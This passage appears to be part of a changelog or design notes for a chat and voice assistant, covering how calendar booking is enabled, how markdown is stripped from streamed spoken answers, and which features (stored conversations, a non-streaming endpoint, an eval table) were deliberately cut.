- **Booking is on only when `CAL_API_KEY` is set and `CAL_EVENT_TYPE_ID` is a number,** everywhere it is checked (prompt, tools, status page, `/ready`); before, the key alone turned it on and every booking then failed.
- **Spoken answers lose markdown as they stream:** a link becomes its label and `**`, `__`, `#` and list markers are dropped even when a token cuts them in half, and the voice prompt asks for no links.

## Cut on purpose

- Conversations and messages tables, thumbs up and down: nobody logs in, and keeping visitor text is a privacy cost with no use.
- A non-streaming chat endpoint: the web UI only uses the stream, and voice has its own route.
- An `eval_runs` table: the status page reads the committed eval result file.
